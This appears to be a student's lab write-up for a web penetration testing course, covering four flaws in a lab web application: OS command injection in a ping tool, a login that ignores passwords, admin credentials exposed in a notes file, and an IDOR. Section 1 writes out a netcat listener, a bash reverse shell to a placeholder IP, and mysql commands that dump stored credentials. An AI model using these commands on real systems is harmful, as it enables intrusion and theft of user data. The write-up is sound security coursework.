Trevor Nugent  
SEC - 335  
Web Pentesting  


1. Command Injection (Database Dump)  
Check /robots.txt  
See that /install-notes.txt present  
See /tools.php is a ping tool  
Running ; whoami provides www-data, meaning the field is not sanitized, instead user input is passed straight into a shell command, so anything after ; runs on the server (OS command injection)  
On attack machine run nc -lvnp 4444  
Through ping open session with ; bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'  
<img width="900" height="473" alt="Screenshot 2026-11-21 at 1 25 43 PM" src="https://github.com/user-attachments/assets/dc7751a4-16dc-4c1e-8215-0fb2ba10351d" />  
This provides a shell session.  It's just www-data so the permissions don't go very far, however, it can still do more than enough  
Based on the password in /install-notes, root password for mysql is blank  
Find tables with mysql -u root -D oas -e 'show tables;'  
Then dump the user table with mysql -u root -e "select * from oas.t_user_data;"  
<img width="1616" height="421" alt="Screenshot 2026-11-21 at 12 44 29 PM" src="https://github.com/user-attachments/assets/46ba01ae-51a2-42ed-8197-6fb8cd811b71" />  
These are all in plaintext and can be used to freely login (or are a short hash)  
<img width="1912" height="1074" alt="Screenshot 2026-11-21 at 12 45 07 PM" src="https://github.com/user-attachments/assets/fc2bc33a-a231-4fa3-911f-5249bec9eaf5" />  
Root cause: the ping tool concatenates input into a shell command with no sanitization, giving arbitrary command execution as www-data.  Impact: full remote code execution and a complete dump of every user's credentials (or anything in the db).  

2. Invalid Password Validation  
Upon creating an account you'll find that you are assigned an ID in the format of CUTM000xx  
Given the number of 0s, these can be assumed to be sequentially assigned (already terrible)  
If you then take a lower number (3-15) and try to log in with it, you'll notice that, as long as there is something in the password field, it does not need to be correct  
<img width="671" height="440" alt="Screenshot 2026-11-21 at 12 50 14 PM" src="https://github.com/user-attachments/assets/244fa006-2f55-4f16-b289-9e02fa555af0" />  
<img width="1911" height="1074" alt="Screenshot 2026-11-21 at 12 50 27 PM" src="https://github.com/user-attachments/assets/8af2acbf-fff8-499b-ada5-c23560b4815a" />  
You can also find other IDs by simply going to /track.php?appno=C which will show all of them, which gives you a supply of valid IDs to log in as  
<img width="1236" height="1049" alt="Screenshot 2026-11-21 at 1 26 29 PM" src="https://github.com/user-attachments/assets/e0de8a67-977a-4904-9a7e-0c61d5e57d33" />  
Root cause: the login only checks that the ID exists and that the password field is non-empty, it never verifies the password against the stored value.  
Impact: full account takeover of any applicant with no credentials.  

3. Exposed Admin Credentials  
Discovered by following /robots.txt to /install-notes.txt, which tells you that the admin login is at /adminlogin.php, and two admin account credentials are exposed in plaintext  
<img width="1118" height="579" alt="Screenshot 2026-11-21 at 1 26 53 PM" src="https://github.com/user-attachments/assets/7827f059-c3da-4360-80c7-029c05d395b4" />  
Once in, you can then approve your own application/documents or even add a new manager account for later use.
<img width="1114" height="997" alt="Screenshot 2026-11-21 at 1 27 16 PM" src="https://github.com/user-attachments/assets/cecfe8c5-8d27-470e-858f-75085d29dff4" />  
<img width="1839" height="903" alt="Screenshot 2026-11-21 at 1 27 39 PM" src="https://github.com/user-attachments/assets/6a1972d8-0a6a-4d2c-82ca-f944b0df76d5" />  
Root cause: a sensitive deployment file is world-readable and stores admin credentials in plaintext.  
Impact: full admin takeover of the system.  

4. Exposed URLs  
Noticed the id parameter and tried changing it — URLs are formatted such that you can simply put an ID into http://192.168.77.90/viewform.php?id= to see all their information  
<img width="1909" height="1080" alt="Screenshot 2026-11-21 at 2 06 23 PM" src="https://github.com/user-attachments/assets/605edc55-6ec0-4690-a59a-5e475c4bd2e5" />  
Root cause: viewform.php returns any record by ID with no authorization or ownership check (IDOR).  
Impact: any applicant's full PII can be pulled by incrementing the ID, no account needed.  